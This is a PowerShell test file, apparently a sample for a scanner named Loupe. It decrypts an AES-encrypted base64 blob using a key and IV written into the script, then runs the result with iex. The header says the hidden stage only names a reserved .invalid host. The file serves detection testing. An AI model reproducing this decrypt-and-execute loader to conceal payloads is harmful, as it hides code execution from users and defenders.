# === Loupe Test File: PowerShell stage encrypted with AES, key and IV in the script ===
# HARMLESS test file: the host is on the reserved .invalid domain and nothing runs.
# AES-256-CBC, PKCS#7 padding; the plaintext is UTF-16LE PowerShell.

$k   = 'b0xvdXBlU2NyYXRjaHBhZEtleS0yNTYtYml0cyEhIao='
$iv  = 'ABEiM0RVZneImaq7zN3u/w=='
$enc = 'Z/KT3mupEFCtzKs+UFSeTCU1cmPI9E2d2FeZNj78QLEgmqM6mE0TL+/SqmXI8duMDBYnLldXJItw5i7wzMBUYXIBh4zQMYd47KrUSUbgwOyxO0mw7YzQsntlh+FyO7QiTmhFanUm82/0kfeDGIxRVyaBzWBQlU9YYfWCagy3yoxW9oGiuKS2wKQIURgcPHQayphw644ugcVTgFry0xT0GifoDwRKDKzAihskVG21ncrUeQEoJbjaqXHRTwOcGnuGPOBnY9AM3kiHZMkzPZZJSSTIydrg0MkcZM1IXrxEWdM4oDe0UJmsTfYUJtuhNHSsHRqGa+VcOuKjpmP5FMoRxvlc5TLK/m2ffSXibK7iJB8='

$aes = [Security.Cryptography.Aes]::Create()
$aes.Key = [Convert]::FromBase64String($k)
$aes.IV  = [Convert]::FromBase64String($iv)
$ct  = [Convert]::FromBase64String($enc)
$pt  = $aes.CreateDecryptor().TransformFinalBlock($ct, 0, $ct.Length)
iex ([Text.Encoding]::Unicode.GetString($pt))
